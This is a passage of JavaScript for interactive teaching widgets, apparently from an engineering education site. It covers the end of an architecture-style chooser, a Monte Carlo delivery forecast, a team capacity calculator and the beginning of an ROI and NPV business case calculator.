        why: 'Each bounded context is a service with its own data, owned by one team and deployed on its own, so many teams can move independently and scale parts separately.',
        watch: 'Network calls, distributed data and observability cost real money and skill; wrong boundaries give you a distributed monolith.' },
      { id: 'serverless', name: 'Serverless and functions', fam: 'Managed, event-triggered functions', m: '08-service-architectures',
        team: { solo: 9, few: 8, many: 6, huge: 5 }, domain: { simple: 9, moderate: 6, complex: 3 }, scale: { low: 8, spiky: 10, high: 7, extreme: 4 },
        change: { slow: 6, weekly: 8, daily: 8 }, flow: { request: 7, events: 10, data: 7, ai: 7, extensible: 3 }, ops: { basic: 8, solid: 8, platform: 6 }, budget: { tight: 9, normal: 8, invest: 6 },
        qa: { Simplicity: 2, Cost: 3, Scalability: 3, Deployability: 3, 'Fault tolerance': 2, Evolvability: 2 },
        why: 'Functions and managed services that scale to zero and to sudden peaks, billed per use, with almost no servers to run.',
        watch: 'Cold starts, execution limits, vendor lock-in, and costs that can overtake containers at steady high load.' },
      { id: 'eda', name: 'Event-driven architecture', fam: 'Producers and consumers through a broker', m: '09-event-driven-reactive',
        team: { solo: 3, few: 6, many: 8, huge: 9 }, domain: { simple: 3, moderate: 7, complex: 8 }, scale: { low: 3, spiky: 9, high: 9, extreme: 8 },
        change: { slow: 4, weekly: 7, daily: 9 }, flow: { request: 3, events: 10, data: 8, ai: 6, extensible: 6 }, ops: { basic: 1, solid: 6, platform: 10 }, budget: { tight: 3, normal: 6, invest: 9 },
        qa: { Simplicity: 1, Cost: 2, Scalability: 3, Deployability: 3, 'Fault tolerance': 3, Evolvability: 3 },
        why: 'Components publish facts (OrderPlaced) and others react, so new consumers plug in without changing producers and peaks are absorbed by the broker.',
        watch: 'Eventual consistency, harder debugging and error handling; you need idempotent consumers, tracing and schema governance.' },
      { id: 'space', name: 'Space-based architecture', fam: 'Processing units on an in-memory data grid', m: '09-event-driven-reactive',
        team: { solo: 1, few: 3, many: 6, huge: 7 }, domain: { simple: 4, moderate: 6, complex: 5 }, scale: { low: 1, spiky: 8, high: 8, extreme: 10 },
        change: { slow: 4, weekly: 5, daily: 6 }, flow: { request: 7, events: 7, data: 3, ai: 2, extensible: 2 }, ops: { basic: 0, solid: 4, platform: 9 }, budget: { tight: 0, normal: 4, invest: 9 },
        qa: { Simplicity: 1, Cost: 1, Scalability: 3, Deployability: 2, 'Fault tolerance': 3, Evolvability: 2 },
        why: 'Replicated in-memory data in every processing unit removes the database from the hot path, so extreme bursts are served at memory speed.',
        watch: 'Complex and expensive; data written back asynchronously can be lost or conflict, and testing at real scale is hard.' },
      { id: 'pipeline', name: 'Pipeline (pipes and filters)', fam: 'Stages that transform a stream', m: '07-classic-styles',
        team: { solo: 9, few: 8, many: 6, huge: 6 }, domain: { simple: 8, moderate: 7, complex: 4 }, scale: { low: 8, spiky: 6, high: 7, extreme: 3 },
        change: { slow: 8, weekly: 8, daily: 6 }, flow: { request: 2, events: 6, data: 10, ai: 6, extensible: 4 }, ops: { basic: 8, solid: 9, platform: 8 }, budget: { tight: 9, normal: 8, invest: 6 },
        qa: { Simplicity: 3, Cost: 3, Scalability: 2, Deployability: 2, 'Fault tolerance': 2, Evolvability: 2 },
        why: 'Independent filters connected by pipes, each doing one transformation: easy to reason about, test, reorder and scale stage by stage.',
        watch: 'Poor fit for interactive request and response; shared error handling and back-pressure need design.' },
      { id: 'microkernel', name: 'Microkernel (plug-ins)', fam: 'A small core extended by plug-ins', m: '07-classic-styles',
        team: { solo: 7, few: 8, many: 6, huge: 5 }, domain: { simple: 6, moderate: 8, complex: 7 }, scale: { low: 8, spiky: 5, high: 4, extreme: 2 },
        change: { slow: 8, weekly: 8, daily: 5 }, flow: { request: 4, events: 4, data: 4, ai: 4, extensible: 10 }, ops: { basic: 7, solid: 8, platform: 6 }, budget: { tight: 6, normal: 8, invest: 8 },
        qa: { Simplicity: 2, Cost: 3, Scalability: 1, Deployability: 2, 'Fault tolerance': 2, Evolvability: 3 },
        why: 'A stable core with a plug-in contract, so features, customer variations and third-party extensions are added without touching the core.',
        watch: 'The plug-in contract becomes a public API you must version; a bad plug-in can still take the core down.' },
      { id: 'ai', name: 'AI application architecture', fam: 'Gateway, retrieval, tools and guardrails', m: '14-ai-system-architecture',
        team: { solo: 7, few: 8, many: 7, huge: 6 }, domain: { simple: 6, moderate: 7, complex: 7 }, scale: { low: 7, spiky: 7, high: 6, extreme: 3 },
        change: { slow: 5, weekly: 8, daily: 7 }, flow: { request: 2, events: 2, data: 3, ai: 10, extensible: 2 }, ops: { basic: 4, solid: 8, platform: 9 }, budget: { tight: 5, normal: 8, invest: 8 },
        qa: { Simplicity: 2, Cost: 1, Scalability: 2, Deployability: 2, 'Fault tolerance': 2, Evolvability: 3 },
        why: 'An LLM gateway, retrieval-augmented generation over your own data, tools exposed through MCP, and guardrails and evaluations around the model, added to whichever style the rest of the system uses.',
        watch: 'Non-deterministic outputs, token cost and latency, prompt injection through retrieved content; build the evaluation set before the feature.' },
      { id: 'cells', name: 'Cloud-native cells and regions', fam: 'Isolated copies of the stack', m: '11-cloud-native-architecture',
        team: { solo: 1, few: 3, many: 7, huge: 10 }, domain: { simple: 5, moderate: 5, complex: 5 }, scale: { low: 1, spiky: 6, high: 9, extreme: 8 },
        change: { slow: 4, weekly: 6, daily: 8 }, flow: { request: 8, events: 7, data: 5, ai: 6, extensible: 4 }, ops: { basic: 0, solid: 3, platform: 10 }, budget: { tight: 0, normal: 3, invest: 10 },
        qa: { Simplicity: 1, Cost: 1, Scalability: 3, Deployability: 3, 'Fault tolerance': 3, Evolvability: 2 },
        why: 'The whole stack is copied into cells (and regions), each serving a slice of customers, so a bad deploy or failure hits only one cell.',
        watch: 'Routing, data placement and running many copies are costly; only worth it at large scale or strict availability targets.' }
    ];
    var LVL = ['', 'low', 'medium', 'high'];
    function sel(k) {
      return '<label class="play-mini">' + esc(Q[k][0]) + ' <select class="play-select" data-f="' + k + '">' +
        Q[k][2].map(function (o) { return '<option value="' + o[0] + '">' + esc(o[1]) + '</option>'; }).join('') + '</select></label>';
    }
    function answerText(k, v) { var o = Q[k][2].filter(function (x) { return x[0] === v; })[0]; return o ? o[1] : v; }
    frame(box, 'Architecture style chooser', '' +
      '<p class="play-label">Start from a scenario</p>' +
      '<div class="db-presets">' + Object.keys(PRESETS).map(function (k) { return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="false">' + esc(PRESETS[k][0]) + '</button>'; }).join('') + '</div>' +
      '<p class="play-hint" data-o="note"></p>' +
      '<p class="play-label">Or describe your situation</p>' +
      '<div class="db-pick-grid">' + KEYS.map(sel).join('') + '</div>' +
      '<ol class="db-results" data-o="list"></ol>' +
      '<p class="play-result" data-o="combo"></p>' +
      '<p class="play-msg">The score weighs the shape of the work most, then team size and load, then business rules, pace of change, operations maturity and budget. Styles combine: most real systems are a modular monolith or a few services, with event-driven parts and a clean core where the rules are hard. Treat the result as a shortlist to argue about, then record the decision in an <a data-o="adr" href="#">architecture decision record</a>.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    var root = dbRoot();
    $('[data-o=adr]', box).setAttribute('href', root + '/architecture/16-decisions-evaluation.html');
    function run() {
      var v = {};
      KEYS.forEach(function (k) { v[k] = f(k).value; });
      var max = KEYS.reduce(function (a, k) { return a + Q[k][1] * 10; }, 0);
      var ranked = S.map(function (s) {
        var parts = KEYS.map(function (k) { return { k: k, score: s[k][v[k]] != null ? s[k][v[k]] : 5 }; });
        var raw = parts.reduce(function (a, p) { return a + Q[p.k][1] * p.score; }, 0);
        return { s: s, parts: parts, fit: Math.max(0, Math.min(99, Math.round(raw / max * 100))) };
      }).sort(function (a, b) { return b.fit - a.fit; });
      var top = ranked.slice(0, 4);
      $('[data-o=list]', box).innerHTML = top.map(function (r, i) {
        var s = r.s, sorted = r.parts.slice().sort(function (a, b) { return b.score - a.score; });
        var best = sorted.slice(0, 2).map(function (p) { return Q[p.k][0].toLowerCase(); }).join(' and ');
        var worst = sorted[sorted.length - 1];
        var weak = worst.score <= 4 ? ' Weakest fit: ' + Q[worst.k][0].toLowerCase() + ' (' + answerText(worst.k, v[worst.k]).toLowerCase() + ').' : '';
        var chips = Object.keys(s.qa).map(function (q) {
          var l = s.qa[q]; return '<li class="' + (l === 3 ? 'hi' : l === 1 ? 'lo' : '') + '">' + esc(q) + ': ' + LVL[l] + '</li>';
        }).join('');
        return '<li class="db-result arch-result' + (i === 0 ? ' is-top' : '') + '"><span class="db-rank">' + (i + 1) + '</span>' +
          '<p class="db-name">' + esc(s.name) + '<small>' + esc(s.fam) + '</small><span class="db-fit">' + r.fit + '% fit</span></p>' +
          '<p class="db-why">' + esc(s.why) + ' Fits best on ' + esc(best) + '.' + esc(weak) + '</p>' +
          '<ul class="arch-qa" aria-label="Trade-off profile">' + chips + '</ul>' +
          '<p class="db-also"><strong>Watch out:</strong> ' + esc(s.watch) + ' <a href="' + root + '/architecture/' + s.m + '.html">Read module ' + s.m.slice(0, 2) + '</a></p></li>';
      }).join('');
      var ids = top.map(function (r) { return r.s.id; }), tips = [];
      if (v.domain === 'complex' && ids.indexOf('hexagonal') !== 0) tips.push('the rules are complex, so give each deployable a hexagonal or clean core and find the boundaries with domain-driven design (modules 05 and 12)');
      if ((v.team === 'solo' || v.ops === 'basic') && ids.indexOf('micro') === -1) tips.push('microservices rank low here: with ' + (v.team === 'solo' ? 'one team' : 'basic operations') + ' the network, data and monitoring costs outweigh independent deploys, so start with a modular monolith you can split later');
      if (v.flow === 'events' || v.flow === 'data') tips.push('use a broker or a log for the parts that react to events, and keep request and response paths simple (modules 09 and 10)');
      if (v.flow === 'ai') tips.push('the AI parts sit on top of the main style: put the model behind a gateway, ground it in your data with retrieval, and expose actions as narrow tools');
      if (v.scale === 'extreme') tips.push('for extreme bursts, take the database off the hot path (in-memory grids, queues, pre-allocation) and test at real load');
      var combo = $('[data-o=combo]', box);
      combo.className = 'play-result ok';
      combo.innerHTML = '<strong>Start with ' + esc(top[0].s.name.toLowerCase()) + '.</strong> ' +
        (tips.length ? 'Also: ' + esc(tips.join('; ')) + '.' : 'Revisit the choice when team size, load or the pace of change moves a step, and keep boundaries clean so the next step is cheap.');
    }
    function preset(k) {
      var p = PRESETS[k]; if (!p) return;
      var vals = p[1].split(' ');
      KEYS.forEach(function (n, i) { f(n).value = vals[i]; });
      $('[data-o=note]', box).textContent = p[2];
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    $all('[data-f]', box).forEach(function (el) {
      el.addEventListener('change', function () {
        $('[data-o=note]', box).textContent = '';
        $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); });
        run();
      });
    });
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { preset(b.getAttribute('data-p')); }); });
    if (PRESETS[opt(box, 'preset', 'startup')]) preset(opt(box, 'preset', 'startup')); else run();
  };

  /* ======================================================================
     Engineering Leadership playgrounds: forecast, teamcap, roi, wsjf
     ====================================================================== */
  function ldRng(seed) {
    var a = seed >>> 0;
    return function () {
      a = (a + 0x6D2B79F5) >>> 0;
      var t = Math.imul(a ^ (a >>> 15), 1 | a);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }
  function ldPct(sorted, p) {
    if (!sorted.length) return NaN;
    var i = Math.min(sorted.length - 1, Math.max(0, Math.ceil(p / 100 * sorted.length) - 1));
    return sorted[i];
  }
  function ldMoney(n) {
    var s = Math.round(Math.abs(n)).toString().replace(/\B(?=(\d{3})+(?!\d))/g, ',');
    return (n < 0 ? '-' : '') + s;
  }
  function ldDate(d) {
    var M = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    return d.getDate() + ' ' + M[d.getMonth()] + ' ' + d.getFullYear();
  }
  function ldIso(d) { return d.getFullYear() + '-' + ('0' + (d.getMonth() + 1)).slice(-2) + '-' + ('0' + d.getDate()).slice(-2); }
  function ldParseDate(s) { var m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(String(s || '').trim()); return m ? new Date(+m[1], +m[2] - 1, +m[3]) : null; }
  function ldAddDays(d, n) { var x = new Date(d.getTime()); x.setDate(x.getDate() + n); return x; }
  function ldNextMonday() { var d = new Date(); d.setHours(0, 0, 0, 0); var k = (8 - d.getDay()) % 7 || 7; return ldAddDays(d, k); }

  /* forecast: Monte Carlo "when will it be done?" and "how many by a date?" */
  PLAY.forecast = function (box) {
    var start = ldNextMonday(), target = ldAddDays(start, 7 * 13);
    frame(box, 'Monte Carlo delivery forecast', '' +
      '<div class="db-presets" data-o="modes">' +
        '<button type="button" class="play-btn ghost sm" data-m="when" aria-pressed="true">When will these items be done?</button>' +
        '<button type="button" class="play-btn ghost sm" data-m="howmany" aria-pressed="false">How many items by a date?</button>' +
      '</div>' +
      '<div class="sd-grid">' +
        '<label class="play-mini grow">Items finished per week, recent weeks <input class="play-input" data-f="tp" value="' + esc(opt(box, 'throughput', '4,6,3,5,7,2,5,4,6,5,3,6')) + '"></label>' +
        '<label class="play-mini" data-w="when">Items left <input class="play-input num" data-f="items" inputmode="decimal" value="' + esc(opt(box, 'items', '45')) + '"></label>' +
        '<label class="play-mini">Start date <input class="play-input num" type="date" data-f="start" value="' + ldIso(start) + '"></label>' +
        '<label class="play-mini" data-w="howmany" hidden>Target date <input class="play-input num" type="date" data-f="target" value="' + ldIso(target) + '"></label>' +
      '</div>' +
      '<table class="play-table sd-calc"><thead><tr><th>Confidence</th><th>Forecast</th><th>Meaning</th></tr></thead><tbody data-o="rows"></tbody></table>' +
      '<svg class="ld-chart" viewBox="0 0 560 215" role="img" aria-label="Histogram of simulated outcomes" data-o="chart"></svg>' +
      '<p class="play-result" data-o="res"></p>' +
      '<p class="play-msg">Each of the 10,000 runs replays the future by picking one of your past weeks at random for every week ahead, until the items are done (or until the target date). The spread of the runs is the forecast. It assumes the future looks like the sampled past: same team, same kind of work, same way of splitting it. Use 10 or more recent weeks, re-run it every week, and quote the 85% line for commitments, never the 50% line.</p>');
    var mode = 'when';
    function f(n) { return $('[data-f=' + n + ']', box); }
    function tp() { return String(f('tp').value).split(/[\s,;]+/).map(function (x) { return parseFloat(x); }).filter(function (x) { return isFinite(x) && x >= 0; }); }
    function bars(values, unit, lines, xfmt) {
      var min = values[0], max = values[values.length - 1], counts = {}, k;
      var span = max - min, bin = span > 60 ? Math.ceil(span / 60) : 1;
      values.forEach(function (v) { k = Math.floor((v - min) / bin); counts[k] = (counts[k] || 0) + 1; });
      var nb = Math.floor(span / bin) + 1, top = 0;
      for (k = 0; k < nb; k++) top = Math.max(top, counts[k] || 0);
      var x0 = 40, x1 = 545, y0 = 170, h = 104, w = (x1 - x0) / nb, out = '';
      out += '<path class="k-line" d="M' + x0 + ' ' + y0 + 'H' + x1 + '"/>';
      for (k = 0; k < nb; k++) {
        var c = counts[k] || 0, bh = top ? c / top * h : 0;
        out += '<rect class="k-pod-new" x="' + (x0 + k * w + 0.5).toFixed(1) + '" y="' + (y0 - bh).toFixed(1) + '" width="' + Math.max(1, w - 1).toFixed(1) + '" height="' + bh.toFixed(1) + '"/>';
      }
      var labelEvery = Math.max(1, Math.ceil(nb / 8));
      for (k = 0; k < nb; k += labelEvery) {
        out += '<text class="k-t-sm k-t-c" x="' + (x0 + k * w + w / 2).toFixed(1) + '" y="' + (y0 + 16) + '">' + esc(xfmt(min + k * bin)) + '</text>';
      }
      out += '<text class="k-t-sm" x="' + x0 + '" y="208">' + esc(unit) + '</text>';
      lines.forEach(function (ln, i) {
        var x = x0 + ((ln.v - min) / bin + 0.5) * w;
        out += '<path class="' + ln.cls + ' k-dash" d="M' + x.toFixed(1) + ' 58V' + y0 + '"/>';
        out += '<text class="k-t-sm k-t-b ' + ln.tcls + '" x="' + (x + (ln.right ? -4 : 4)).toFixed(1) + '" y="' + (16 + i * 14) + '"' + (ln.right ? ' text-anchor="end"' : '') + '>' + esc(ln.label) + '</text>';
      });
      return out;
    }
    function run() {
      var hist = tp(), res = $('[data-o=res]', box), rows = $('[data-o=rows]', box), chart = $('[data-o=chart]', box);
      var st = ldParseDate(f('start').value) || start;
      if (hist.length < 3 || !hist.some(function (x) { return x > 0; })) {
        rows.innerHTML = ''; chart.innerHTML = '';
        res.className = 'play-result bad';
        res.textContent = 'Enter at least three weeks of throughput, with at least one week above zero.';
        return;
      }
      var rnd = ldRng(20270104), N = 10000, i, out = [];
      var mean = hist.reduce(function (a, b) { return a + b; }, 0) / hist.length;
      if (mode === 'when') {
        var items = Math.max(1, Math.round(sdN(f('items').value, 1)));
        for (i = 0; i < N; i++) {
          var done = 0, wk = 0;
          while (done < items && wk < 520) { done += hist[Math.floor(rnd() * hist.length)]; wk++; }
          out.push(wk);
        }
        out.sort(function (a, b) { return a - b; });
        var p50 = ldPct(out, 50), p85 = ldPct(out, 85), p95 = ldPct(out, 95);
        function at(w) { return ldDate(ldAddDays(st, 7 * w - 3)); }
        rows.innerHTML = [[50, p50, 'a coin toss: half the runs finished later'], [85, p85, 'the usual answer for a commitment'], [95, p95, 'for a date that must not move']].map(function (r) {
          return '<tr><td>' + r[0] + '%</td><td>' + r[1] + ' weeks, by ' + at(r[1]) + '</td><td>' + r[2] + '</td></tr>';
        }).join('');
        chart.innerHTML = bars(out, 'weeks to finish ' + items + ' items (number of runs per week, 10,000 runs)', [
          { v: p50, label: '50%: ' + p50 + ' wk', cls: 'k-line-helm', tcls: 'k-t-helm' },
          { v: p85, label: '85%: ' + p85 + ' wk', cls: 'k-line-ok', tcls: 'k-t-ok' },
          { v: p95, label: '95%: ' + p95 + ' wk', cls: 'k-line-bad', tcls: 'k-t-bad', right: true }
        ], function (v) { return String(v); });
        res.className = 'play-result ok';
        res.innerHTML = 'Say: "With 85% confidence we finish the ' + items + ' items by <strong>' + at(p85) + '</strong>; half the time it will be by ' + at(p50) + '." The average of ' + sdFmt(mean) + ' items a week alone would have said ' + Math.ceil(items / mean) + ' weeks, which is close to the 50% line: a single-number estimate is a coin toss.';
      } else {
        var tg = ldParseDate(f('target').value) || target;
        var weeks = Math.floor((tg - st) / (7 * 86400000));
        if (weeks < 1) { rows.innerHTML = ''; chart.innerHTML = ''; res.className = 'play-result bad'; res.textContent = 'Pick a target date at least a week after the start date.'; return; }
        for (i = 0; i < N; i++) {
          var sum = 0;
          for (var w = 0; w < weeks; w++) sum += hist[Math.floor(rnd() * hist.length)];
          out.push(sum);
        }
        out.sort(function (a, b) { return a - b; });
        var q50 = ldPct(out, 50), q85 = ldPct(out, 15), q95 = ldPct(out, 5);
        rows.innerHTML = [[50, q50, 'half the runs did more'], [85, q85, 'plan on this many'], [95, q95, 'almost certainly at least this many']].map(function (r) {
          return '<tr><td>' + r[0] + '%</td><td>at least ' + r[1] + ' items</td><td>' + r[2] + '</td></tr>';
        }).join('');
        chart.innerHTML = bars(out, 'items finished in ' + weeks + ' weeks (number of runs, 10,000 runs)', [
          { v: q95, label: '95%: ' + q95, cls: 'k-line-bad', tcls: 'k-t-bad' },
          { v: q85, label: '85%: ' + q85, cls: 'k-line-ok', tcls: 'k-t-ok' },
          { v: q50, label: '50%: ' + q50, cls: 'k-line-helm', tcls: 'k-t-helm', right: true }
        ], function (v) { return String(v); });
        res.className = 'play-result ok';
        res.innerHTML = 'In the ' + weeks + ' weeks to ' + ldDate(tg) + ', plan on <strong>' + q85 + ' items</strong> (85% confidence). Rank the backlog and draw the line there: items above it are likely, items just below it are possible, the rest are not this time.';
      }
    }
    $all('[data-m]', box).forEach(function (b) {
      b.addEventListener('click', function () {
        mode = b.getAttribute('data-m');
        $all('[data-m]', box).forEach(function (x) { x.setAttribute('aria-pressed', x === b ? 'true' : 'false'); });
        $all('[data-w]', box).forEach(function (el) { el.hidden = el.getAttribute('data-w') !== mode; });
        run();
      });
    });
    $all('[data-f]', box).forEach(function (el) { el.addEventListener('input', debounce(run, 200)); });
    run();
  };

  /* teamcap: turn a team into plannable capacity */
  PLAY.teamcap = function (box) {
    var PRE = {
      sprint: ['A two-week sprint (Developer Experience)', [6, 2, 5, 4, 5, 5, 75, 60, 25, 15]],
      quarter: ['A 13-week quarter (Runtime and Infrastructure)', [6, 13, 5, 30, 13, 4, 70, 60, 25, 15]]
    };
    var F = [['people', 'People'], ['weeks', 'Weeks'], ['days', 'Working days a week'], ['leave', 'Leave and holidays (person-days)'],
      ['oncall', 'On-call or interrupt duty (person-days)'], ['meet', 'Meetings (hours a person a week)'], ['focus', 'Focus factor (%)'],
      ['road', 'Roadmap (%)'], ['ktlo', 'Keeping the lights on (%)'], ['debt', 'Tech debt and improvement (%)']];
    var p0 = opt(box, 'weeks', '') && +opt(box, 'weeks', '2') > 4 ? 'quarter' : 'sprint';
    frame(box, 'Team capacity calculator', '' +
      '<div class="db-presets">' + Object.keys(PRE).map(function (k) {
        return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="false">' + esc(PRE[k][0]) + '</button>';
      }).join('') + '</div>' +
      '<div class="sd-grid">' + F.map(function (x) { return sdField(x[0], x[1], ''); }).join('') + '</div>' +
      '<p class="play-label">Where the time goes (person-days)</p>' +
      '<div class="mat-bars" data-o="bars"></div>' +
      '<p class="play-result" data-o="res"></p>' +
      '<p class="play-msg">The focus factor is the share of the remaining time that turns into planned work after code review, helping colleagues, context switching and small unplanned tasks; 60% to 80% is common, and your own history is the best source. The three allocation percentages split the plannable time; at the shop each platform team plans about 60% roadmap, 25% keeping the lights on and 15% technical debt. Track interrupts for a few sprints to check the split is real.</p>');
    function f(n) { return $('[data-f=' + n + ']', box); }
    function v(n) { return Math.max(0, sdN(f(n).value, 0)); }
    function preset(k) {
      var p = PRE[k]; F.forEach(function (x, i) { f(x[0]).value = p[1][i]; });
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    function bar(label, val, max, cls) {
      return '<div class="mat-bar' + (cls || '') + '"><span>' + esc(label) + '</span><span class="mb-track"><span class="mb-fill" style="width:' + (max ? Math.max(0, Math.min(100, val / max * 100)).toFixed(1) : 0) + '%"></span></span><span class="mb-lvl">' + sdFmt(Math.round(val * 10) / 10) + '</span></div>';
    }
    function run() {
      var people = v('people'), weeks = v('weeks'), days = v('days'), gross = people * weeks * days;
      var leave = Math.min(gross, v('leave')), avail = gross - leave;
      var oncall = Math.min(avail, v('oncall')), afterOn = avail - oncall;
      var meet = Math.min(afterOn, v('meet') * weeks * Math.max(0, people - oncall / Math.max(1, weeks * days)) / 8), afterMeet = afterOn - meet;
      var focus = Math.min(100, v('focus')) / 100, plan = afterMeet * focus;
      var r = v('road'), k = v('ktlo'), d = v('debt'), tot = r + k + d;
      var html = bar('Gross', gross, gross) + bar('After leave', avail, gross) + bar('After on-call', afterOn, gross) +
        bar('After meetings', afterMeet, gross) + bar('Plannable', plan, gross, ' is-low') +
        bar('Roadmap', tot ? plan * r / tot : 0, gross) + bar('Keep the lights on', tot ? plan * k / tot : 0, gross) + bar('Debt, improvement', tot ? plan * d / tot : 0, gross);
      $('[data-o=bars]', box).innerHTML = html;
      var res = $('[data-o=res]', box);
      if (Math.abs(tot - 100) > 0.01) {
        res.className = 'play-result bad';
        res.textContent = 'The three allocations add up to ' + sdFmt(tot) + '%, not 100%. The split above is scaled to 100%; fix the percentages so the plan says what you mean.';
        return;
      }
      res.className = 'play-result ok';
      res.innerHTML = 'Of ' + sdFmt(gross) + ' person-days on paper, about <strong>' + sdFmt(Math.round(plan)) + '</strong> are plannable (' + (gross ? Math.round(plan / gross * 100) : 0) + '%), and <strong>' + sdFmt(Math.round(plan * r / 100)) + ' person-days</strong> go to roadmap work: roughly ' + sdFmt(Math.round(plan * r / 100 / Math.max(1, days) * 10) / 10) + ' person-weeks. Plan the roadmap against that number, not against ' + sdFmt(people) + ' people &times; ' + sdFmt(weeks) + ' weeks.';
    }
    $all('[data-f]', box).forEach(function (el) {
      el.addEventListener('input', debounce(function () { $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); }); run(); }, 150));
    });
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { preset(b.getAttribute('data-p')); }); });
    preset(p0);
    if (opt(box, 'people', '')) { f('people').value = opt(box, 'people', '6'); run(); }
  };

  /* roi: business case with ROI, NPV and payback, low / expected / high */
  PLAY.roi = function (box) {
    var PRE = {
      aiteam: ['Data and AI Platform team', [100000, 1160000, 1820000, 40, 3, 10, 60, 130]],
      portal: ['Buy a commercial portal', [90000, 210000, 330000, 70, 3, 10, 70, 120]]
    };
    var F = [['once', 'One-off cost (year 0)'], ['yearly', 'Running cost a year'], ['benefit', 'Benefit a year at full speed'], ['ramp', 'Benefit in year 1 (%)'],
      ['years', 'Years'], ['rate', 'Discount rate (%)'], ['low', 'Low case: benefit (%)'], ['high', 'High case: benefit (%)']];
    frame(box, 'Business case calculator', '' +
      '<div class="db-presets">' + Object.keys(PRE).map(function (k) {
        return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="false">' + esc(PRE[k][0]) + '</button>';
      }).join('') + '</div>' +
      '<div class="sd-grid">' + F.map(function (x) { return sdField(x[0], x[1], ''); }).join('') + '</div>' +
      '<table class="play-table sd-calc"><thead><tr><th>Case</th><th>NPV</th><th>ROI and payback</th></tr></thead><tbody data-o="rows"></tbody></table>' +
      '<svg class="ld-chart" viewBox="0 0 560 235" role="img" aria-label="Cumulative discounted cash flow for the low, expected and high cases" data-o="chart"></svg>' +
      '<p class="play-result" data-o="res"></p>' +
      '<p class="play-msg">Amounts are in any currency. ROI here is (total benefit &minus; total cost) &divide; total cost over the whole period, undiscounted; NPV discounts each year\'s net by (1 + rate)<sup>year</sup>; payback is when the cumulative undiscounted net turns positive. Benefits that are engineers\' time are capacity, not cash, unless you really hire fewer people: say so in the case. The low and high cases scale the benefit only, because benefits are almost always the uncertain side.</p>');
    function f(n) { return $('[data-f=' + n + ']', box); }
    function v(n) { return Math.max(0, sdN(f(n).value, 0)); }
    function preset(k) {
      var p = PRE[k] || PRE.aiteam; F.forEach(function (x, i) { f(x[0]).value = p[1][i]; });
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    function caseOf(mult) {
      var once = v('once'), yearly = v('yearly'), ben = v('benefit') * mult, ramp = Math.min(100, v('ramp')) / 100;
      var years = Math.max(1, Math.min(10, Math.round(v('years')))), rate = v('rate') / 100;
      var cum = -once, dcum = -once, npv = -once, tc = once, tb = 0, payback = null, pts = [dcum];
      for (var y = 1; y <= years; y++) {
        var b = y === 1 ? ben * ramp : ben, net = b - yearly;
        tc += yearly; tb += b;
        var prev = cum; cum += net;
        if (payback === null && cum >= 0 && net > 0) payback = y - 1 + (-prev / net);
        var dnet = net / Math.pow(1 + rate, y); npv += dnet; dcum += dnet; pts.push(dcum);
      }
      return { npv: npv, roi: tc ? (tb - tc) / tc : 0, payback: payback, pts: pts, years: years };
    }
    function run() {
      var cs = [['Low', v('low') / 100, 'k-line-bad', 'k-t-bad'], ['Expected', 1, 'k-line-helm', 'k-t-helm'], ['High', v('high') / 100, 'k-line-ok', 'k-t-ok']].map(function (c) {
        var r = caseOf(c[1]); r.name = c[0]; r.cls = c[2]; r.tcls = c[3]; r.mult = c[1]; return r;
      });
      $('[data-o=rows]', box).innerHTML = cs.map(function (c) {
        return '<tr><td>' + c.name + ' (' + Math.round(c.mult * 100) + '% of benefit)</td><td>' + ldMoney(c.npv) + '</td><td>' + (c.roi >= 0 ? '+' : '') + Math.round(c.roi * 100) + '%, ' + (c.payback === null ? 'no payback in ' + c.years + ' years' : 'pays back in ' + sdFmt(Math.round(c.payback * 10) / 10) + ' years') + '</td></tr>';
      }).join('');
      var all = []; cs.forEach(function (c) { all = all.concat(c.pts); });
      var lo = Math.min(0, Math.min.apply(null, all)), hi = Math.max(0, Math.max.apply(null, all)), years = cs[0].years;
      if (hi === lo) hi = lo + 1;
      var x0 = 70, x1 = 530, y0 = 16, y1 = 184;
      function X(i) { return x0 + i / years * (x1 - x0); }
      function Y(val) { return y1 - (val - lo) / (hi - lo) * (y1 - y0); }
      var svg = '<path class="k-line" d="M' + x0 + ' ' + Y(0).toFixed(1) + 'H' + x1 + '"/>';
      svg += '<text class="k-t-sm k-t-e" x="' + (x0 - 6) + '" y="' + (Y(0) + 4).toFixed(1) + '">0</text>';
      svg += '<text class="k-t-sm k-t-e" x="' + (x0 - 6) + '" y="' + (Y(hi) + 4).toFixed(1) + '">' + esc(sdNum(hi)) + '</text>';
      if (lo < 0) svg += '<text class="k-t-sm k-t-e" x="' + (x0 - 6) + '" y="' + (Y(lo) + 4).toFixed(1) + '">' + esc(sdNum(lo)) + '</text>';
      for (var i = 0; i <= years; i++) svg += '<text class="k-t-sm k-t-c" x="' + X(i).toFixed(1) + '" y="206">year ' + i + '</text>';
      cs.forEach(function (c) {
        svg += '<path class="' + c.cls + '" fill="none" d="' + c.pts.map(function (p, j) { return (j ? 'L' : 'M') + X(j).toFixed(1) + ' ' + Y(p).toFixed(1); }).join('') + '"/>';
        c.pts.forEach(function (p, j) { svg += '<circle class="' + (c.cls === 'k-line-bad' ? 'k-pod-bad' : c.cls === 'k-line-helm' ? 'k-pod-new' : 'k-pod') + '" cx="' + X(j).toFixed(1) + '" cy="' + Y(p).toFixed(1) + '" r="3.5"/>'; });
      });
      svg += '<text class="k-t-sm" x="' + x0 + '" y="226">cumulative discounted net: red low, blue expected, green high</text>';
